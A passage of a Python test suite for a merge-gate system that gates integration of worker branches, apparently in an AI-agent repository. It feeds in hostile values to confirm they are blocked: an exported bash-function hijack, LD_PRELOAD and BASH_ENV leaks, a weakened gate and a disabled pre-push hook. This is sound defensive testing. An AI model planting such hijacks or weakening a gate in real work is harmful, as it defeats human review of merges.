                   **{"BASH_FUNC_bash%%": "() { " + hijack.strip() + "; }"})
    mode.write_text("fail")
    integrate(lead, hostile, "task/one")
    gate_env = dict(line.split("=", 1) for line in (tmp / "gate.env").read_text().splitlines() if "=" in line)
    assert gate_env["PATH"] == "/usr/bin:/bin" and gate_env["HOME"].startswith(str(tmp / "runs")), gate_env
    for leaked in ("PYTHONPATH", "BASH_ENV", "BASH_FUNC_bash%%", "SUDO_LOG", "GIT_CONFIG_NOSYSTEM", "LD_PRELOAD"):
        assert leaked not in gate_env, leaked
    hijacks = (tmp / "hijack").read_text() if (tmp / "hijack").exists() else ""
    assert f"HOME={tmp / 'runs'}" not in hijacks, "no profile, rc file or function ran in the gate"
    for kept in (tmp / "runs").iterdir():
        shutil.rmtree(kept)
    drop_worktrees(lead, env)

    # Exit 0 is not enough: the PASS line must name the candidate's sha and tree.
    for bogus in ("othersha", "othertree", "nopass"):
        mode.write_text(bogus)
        rc, out = integrate(lead, env, "task/one")
        nothing_moved(rc, out, "exited 0 without a PASS line naming")
    assert not list(stamps.glob("*.ok"))

    # Something still runs as the gate account: refused before any gate.
    (tmp / "pgrep.busy").write_text("")
    calls_before = len(gate_calls(tmp))
    rc, out = integrate(lead, env, "task/one")
    nothing_moved(rc, out, "are still running")
    assert len(gate_calls(tmp)) == calls_before
    (tmp / "pgrep.busy").unlink()

    # The gate tree must be the lead's, 2750, and not a link.
    (tmp / "merge-gate").chmod(0o2770)
    rc, out = integrate(lead, env, "task/one")
    assert rc != 0 and "expected" in out and "refusing to run the gate" in out, out
    (tmp / "merge-gate").chmod(0o2750)
    real_root = tmp / "merge-gate"
    link = tmp / "merge-gate-link"
    link.symlink_to(real_root)
    rc, out = integrate(lead, dict(env, MERGE_GATE_ROOT=str(link)), "task/one")
    assert rc != 0 and "symbolic link" in out, out

    # The harness may only regenerate the generated docs.
    rc, out = integrate(lead, dict(env, HARNESS_STRAY="1"), "task/one")
    nothing_moved(rc, out, "changed stray.txt, outside the generated-docs allowlist")

    # The gate passes, --no-push: stamp, fast-forward to a --no-ff merge with the regenerated index, no push.
    mode.write_text("pass")
    rc, out = integrate(lead, env, "task/one", "--message", "merge: task one", "--no-push")
    assert rc == 0, out
    assert "GATE ITSELF CHANGED" not in out and "WARNING" not in out, out
    sha = git(lead, env, "rev-parse", "main")
    tree = git(lead, env, "rev-parse", "main^{tree}")
    assert len(git(lead, env, "rev-list", "--parents", "-n1", "main").split()) == 3, "a merge commit (--no-ff)"
    assert git(lead, env, "log", "-1", "--format=%s", "main") == "merge: task one"
    assert git(lead, env, "show", "main:docs/knowledge-map.md").split() == ["feature-0.txt", "feature-1.txt"]
    assert origin_main() == start, "--no-push pushes nothing"
    stamp = (stamps / f"{sha}.ok").read_text().splitlines()
    assert f"sha={sha}" in stamp and f"tree={tree}" in stamp, stamp
    assert any(line.startswith(f"summary=merge-gate: PASS sha={sha} tree={tree}") for line in stamp), stamp
    assert "tools=unverified (MERGE_GATE_TOOLS=none)" in stamp
    assert not list((tmp / "runs").iterdir()), "the per-run HOME of a pass is removed"
    assert git(lead, env, "worktree", "list", "--porcelain").count("worktree ") == 1, "the worktree is removed"
    git(lead, env, "push", "-q", "origin", "main")  # the stamp lets the lead push later through the hook
    before = origin_main()
    assert before == sha

    # Stale maps: the gate's patch is applied to the allowlisted file, committed, and the candidate gated again.
    worker_branch(lead, env, "task/maps", {"feature-2.txt": "two\n"})
    mode.write_text("maps")
    rc, out = integrate(lead, env, "task/maps")
    assert rc == 0 and "(attempt 2)" in out, out
    merged = origin_main()
    assert git(lead, env, "show", f"{merged}:docs/hubs/maps.md") == "map"
    assert len(git(lead, env, "rev-list", "--parents", "-n1", merged).split()) == 3, "still one merge commit"
    assert list(stamps.glob("*.maps.patch")), "the applied patch is kept"
    before = merged
    # A patch outside the allowlist is refused.
    worker_branch(lead, env, "task/maps-bad", {"feature-3.txt": "three\n"})
    mode.write_text("maps-bad")
    rc, out = integrate(lead, env, "task/maps-bad")
    nothing_moved(rc, out, "touches scripts/evil.sh, outside")
    mode.write_text("pass")

    # The candidate touches the gate: refused without --accept-gate-change.
    worker_branch(lead, env, "task/gate", fake_gate_files("candidate"))
    rc, out = integrate(lead, env, "task/gate")
    nothing_moved(rc, out, "refused: the candidate touches the gate")
    assert "THE GATE ITSELF CHANGED in this candidate: scripts/merge-gate.sh" in out, out
    for touched in ({"scripts/install-hooks.sh": "#!/bin/sh\n"}, {".githooks/pre-push": "#!/bin/sh\nexit 0\n"},
                    {"scripts/lead-integrate.sh": "#!/bin/sh\n"}, {"Makefile": "install-hooks:\n\ttrue\n"}):
        name = "task/touch-" + re.sub(r"[^a-z]", "-", next(iter(touched)))
        worker_branch(lead, env, name, touched)
        rc, out = integrate(lead, env, name)
        nothing_moved(rc, out, "refused: the candidate touches the gate")
    # ... with it: main's gate, then the candidate's; both pass; both summaries in the stamp.
    calls_before = len(gate_calls(tmp))
    rc, out = integrate(lead, env, "task/gate", "--accept-gate-change")
    assert rc == 0, out
    assert [c[0] for c in gate_calls(tmp)[calls_before:]] == ["main", "candidate"], gate_calls(tmp)
    merged = origin_main()
    assert f"summary_candidate_gate=merge-gate: PASS sha={merged} " in (stamps / f"{merged}.ok").read_text()
    before = merged
    # ... and when the candidate's gate fails, nothing moves even though main's passed.
    worker_branch(lead, env, "task/gate-fails", {"scripts/merge-gate.sh": "#!/usr/bin/env bash\nexit 1\n"})
    rc, out = integrate(lead, env, "task/gate-fails", "--accept-gate-change")
    nothing_moved(rc, out, "the candidate merge gate failed")
    # ... and a candidate that deletes the gate is refused.
    git(lead, env, "checkout", "-q", "-b", "task/no-gate", "origin/main")
    git(lead, env, "rm", "-q", "-r", "scripts")
    commit_all(lead, env, "toy: candidate without a gate")
    git(lead, env, "checkout", "-q", "main")
    rc, out = integrate(lead, env, "task/no-gate", "--accept-gate-change")
    nothing_moved(rc, out, "the candidate removes the merge gate")

    # A conflict stops before the gate; the worktree is left for the lead.
    worker_branch(lead, env, "task/conflict", {"shared.txt": "worker\n"})
    other = tmp / "other"
    git(tmp, env, "clone", "-q", str(origin), str(other))
    (other / "shared.txt").write_text("lead\n")
    racing = commit_all(other, env, "toy: someone else's change on main")
    git(other, env, "push", "-q", "--no-verify", "origin", "main")
    calls = (tmp / "gate.calls").read_text()
    rc, out = integrate(lead, env, "task/conflict")
    assert rc != 0 and "merge conflict" in out, out
    assert git(lead, env, "rev-parse", "main") == before and origin_main() == racing
    assert (tmp / "gate.calls").read_text() == calls, "no gate run after a conflict"
    left = [p for p in (lead / ".local/integrate").iterdir() if p.name.startswith("task-conflict-")]
    assert len(left) == 1 and (left[0] / "shared.txt").read_text().startswith("<<<<<<<"), "worktree left for the lead"


def check_integration_bootstrap(tmp: Path):
    """origin/main has no gate yet: the candidate's gate runs, with a warning, and the stamp says so."""
    env, origin, lead = setup_integration(tmp, {})
    worker_branch(lead, env, "task/introduce", fake_gate_files("introduced"))
    rc, out = integrate(lead, env, "task/introduce", "--accept-gate-change")
    assert rc == 0, out
    assert "WARNING: origin/main has no merge gate yet (bootstrap)" in out, out
    assert [c[0] for c in gate_calls(tmp)] == ["introduced"], gate_calls(tmp)
    sha = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    assert "gate=bootstrap" in (lead / f".local/merge-gate/{sha}.ok").read_text()


def check_weakened_gate(tmp: Path):
    """The real gate on main fails a candidate whose own gate was weakened to pass at once."""
    marks = tmp / "marks"
    marks.mkdir()
    env, origin, lead = setup_integration(tmp, toy_gate_files(marks))
    # The real gate runs with PATH=/usr/bin:/bin; its plan needs an interpreter with PyYAML.
    env["MERGE_GATE_PYTHON"] = sys.executable
    start = git(lead, env, "rev-parse", "main")
    worker_branch(lead, env, "task/weaken", {
        "scripts/merge-gate.sh": WEAK_GATE,
        ".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks="third", body="exit 3"),
    })
    rc, out = integrate(lead, env, "task/weaken")
    assert rc != 0 and "refused: the candidate touches the gate" in out, out
    drop_worktrees(lead, env)
    rc, out = integrate(lead, env, "task/weaken", "--accept-gate-change")
    assert rc != 0, out
    assert "THE GATE ITSELF CHANGED in this candidate: scripts/merge-gate.sh" in out, out
    assert "the main merge gate failed" in out, out
    assert "merge-gate-steps: changed run step: validate.yml: third" in out, out
    assert "merge-gate: FAIL step 5/8 validate.yml: third (exit 3" in out, out
    assert "weakened-gate-ran" not in (tmp / "gate.calls").read_text(), "the weakened gate never got to vote"
    assert git(lead, env, "rev-parse", "main") == start
    assert git(lead, env, "--git-dir", str(origin), "rev-parse", "main") == start
    assert not list((lead / ".local/merge-gate").glob("*.ok"))


# ── 5. the pre-push hook ──────────────────────────────────────────────────────────────────────────────────────
def check_hook(tmp: Path):
    env = toy_env(tmp)
    origin = tmp / "hook-origin.git"
    git(tmp, env, "init", "-q", "--bare", str(origin))
    repo = tmp / "hook"
    write_files(repo, {".gitignore": ".local/\n", "a.txt": "a\n"})
    (repo / ".githooks").mkdir()
    shutil.copy(HOOK, repo / ".githooks/pre-push")
    git(repo, env, "init", "-q")
    git(repo, env, "remote", "add", "origin", str(origin))
    first = commit_all(repo, env, "toy: a")
    git(repo, env, "push", "-q", "--no-verify", "origin", "main")
    git(repo, env, "fetch", "-q", "origin")
    hooks = repo / ".git/hooks"

    # Installed as a copy of origin/main's hook, mode 0755; a link from the first version is replaced.
    hooks.mkdir(exist_ok=True)
    (hooks / "pre-push").symlink_to(repo / ".githooks/pre-push")
    out = run(["bash", str(INSTALL_HOOKS)], repo, env).stdout
    assert "origin/main:.githooks/pre-push" in out, out
    installed = hooks / "pre-push"
    assert not installed.is_symlink() and installed.stat().st_mode & 0o777 == 0o755
    assert installed.read_text() == HOOK.read_text()
    # A later change in the working tree does not change the installed hook.
    (repo / ".githooks/pre-push").write_text("#!/bin/sh\nexit 0\n")
    assert installed.read_text() == HOOK.read_text()
    git(repo, env, "checkout", "-q", "--", ".githooks/pre-push")
    run(["bash", str(INSTALL_HOOKS)], repo, env)  # idempotent
    assert git(repo, env, "config", "--get", "core.hooksPath", check=False) == "", "pre-commit hooks keep working"
    foreign = tmp / "foreign"
    git(tmp, env, "clone", "-q", str(origin), str(foreign))
    (foreign / ".git/hooks/pre-push").write_text("#!/bin/sh\necho mine\n")
    result = run(["bash", str(INSTALL_HOOKS)], foreign, env, check=False)
    assert result.returncode != 0 and "not the merge-gate hook" in result.stderr, result.stderr

    stamps = repo / ".local/merge-gate"
    stamps.mkdir(parents=True)

    def push(*extra, bypass=None, cwd=repo):
        e = dict(env)
        if bypass is not None:
            e["MERGE_GATE_BYPASS"] = bypass
        return run(["git", "push", "origin", *extra], cwd, e, check=False)

    (repo / "b.txt").write_text("b\n")
    sha = commit_all(repo, env, "toy: b")
    tree = git(repo, env, "rev-parse", "HEAD^{tree}")
    result = push("main")
    assert result.returncode != 0 and "has no merge-gate stamp" in result.stderr, result.stderr
    assert git(repo, env, "ls-remote", "origin", "refs/heads/main").split()[0] == first
    assert push("main:refs/heads/topic").returncode == 0, "another branch is not the hook's concern"
    # A stamp for another tree: refused.
    (stamps / f"{sha}.ok").write_text(f"sha={sha}\ntree={git(repo, env, 'rev-parse', first + '^{tree}')}\n")
    result = push("main")
    assert result.returncode != 0 and "for another tree" in result.stderr, result.stderr
    # A matching stamp: accepted.
    (stamps / f"{sha}.ok").write_text(f"sha={sha}\ntree={tree}\ndate=2026-12-04T00:00:00Z\nsummary=merge-gate: PASS\n")
    result = push("main")
    assert result.returncode == 0, result.stderr
    assert git(repo, env, "ls-remote", "origin", "refs/heads/main").split()[0] == sha
    # Deleting main is refused.
    result = push(":main")
    assert result.returncode != 0 and "refusing to delete refs/heads/main" in result.stderr, result.stderr
    # A push from a worktree: the main checkout's stamps count.
    wt = tmp / "hook-worktree"
    git(repo, env, "worktree", "add", "-q", "-b", "wt", str(wt), "main")
    (wt / "c.txt").write_text("c\n")
    wsha = commit_all(wt, env, "toy: c from a worktree")
    result = push("HEAD:main", cwd=wt)
    assert result.returncode != 0 and "has no merge-gate stamp" in result.stderr, result.stderr
    (stamps / f"{wsha}.ok").write_text(f"sha={wsha}\ntree={git(wt, env, 'rev-parse', 'HEAD^{tree}')}\n")
    assert push("HEAD:main", cwd=wt).returncode == 0
    # The bypass: accepted, printed and logged with its reason.
    git(repo, env, "merge", "-q", "--ff-only", "wt")
    (repo / "d.txt").write_text("d\n")
    unstamped = commit_all(repo, env, "toy: d")
    assert push("main", bypass="").returncode != 0, "an empty bypass is no bypass"
    result = push("main", bypass="gate host down, operator approved")
    assert result.returncode == 0 and "MERGE GATE BYPASSED" in result.stderr, result.stderr
    log = (stamps / "bypass.log").read_text()
    assert f"sha={unstamped}" in log and "reason=gate host down, operator approved" in log and "ref=refs/heads/main" in log, log


# ── 6. Make's default goal and the documentation ──────────────────────────────────────────────────────────────
def check_default_goal_and_docs():
    makefile = (ROOT / "Makefile").read_text()
    assert ".DEFAULT_GOAL := help" in makefile
    dry = run(["make", "-n"], ROOT, os.environ).stdout
    assert dry and all(line.startswith("echo ") for line in dry.splitlines()), dry  # the default goal only prints
    out = run(["make", "-s"], ROOT, os.environ).stdout
    for target in ("setup-controller", "install-hooks", "lead-integrate.sh"):
        assert target in out, target
    assert run(["make", "-n", "setup-controller"], ROOT, os.environ).stdout.count("venv --clear") == 1
    assert run(["make", "-n", "install-hooks"], ROOT, os.environ).stdout.strip() == "scripts/install-hooks.sh"
    readme = (ROOT / "README.md").read_text()
    assert "make setup-controller" in readme and "requirements-agents.txt" in readme
    assert "scripts/merge-gate.sh" in (ROOT / "AGENTS.md").read_text()
    guide = " ".join((ROOT / "docs/guides/engineering-orchestration.md").read_text().split())
    for needle in ("scripts/lead-integrate.sh", "MERGE_GATE_BYPASS", "claude-gate", "--accept-gate-change",
                   "--no-verify", "branch protection", "/srv/merge-gate"):
        assert needle in guide, needle
    for script in (GATE, INTEGRATE, HOOK, INSTALL_HOOKS):
        subprocess.run(["bash", "-n", str(script)], check=True)
        assert os.access(script, os.X_OK), script
    assert "set -euo pipefail" in INTEGRATE.read_text()


def main():
    check_real_workflows()
    check_role()
    for check in (check_parser, check_tools, check_gate, check_integration, check_integration_bootstrap,
                  check_weakened_gate, check_hook):
        with tempfile.TemporaryDirectory(prefix="merge-gate-test.") as tmp:
            check(Path(tmp))
    check_default_goal_and_docs()
    print("merge gate: parser, tools, gate, integration, pre-push hook, role and default goal ok")


if __name__ == "__main__":
    main()
